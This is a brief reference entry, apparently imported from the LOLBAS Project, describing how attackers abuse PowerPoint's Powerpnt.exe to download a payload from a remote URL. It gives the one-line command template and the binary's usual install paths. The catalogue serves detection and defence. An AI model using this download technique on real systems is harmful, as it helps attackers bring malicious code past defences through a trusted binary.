---
title: "Powerpnt.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Powerpnt.exe

Microsoft Office binary.

## How attackers use it
- **Download** (T1105): Downloads payload from remote server
  `Powerpnt.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files (x86)\Microsoft Office 16\ClientX86\Root\Office16\Powerpnt.exe`
- `C:\Program Files\Microsoft Office 16\ClientX64\Root\Office16\Powerpnt.exe`
- `C:\Program Files (x86)\Microsoft Office\Office16\Powerpnt.exe`
- `C:\Program Files\Microsoft Office\Office16\Powerpnt.exe`
- `C:\Program Files (x86)\Microsoft Office 15\ClientX86\Root\Office15\Powerpnt.exe`
- `C:\Program Files\Microsoft Office 15\ClientX64\Root\Office15\Powerpnt.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
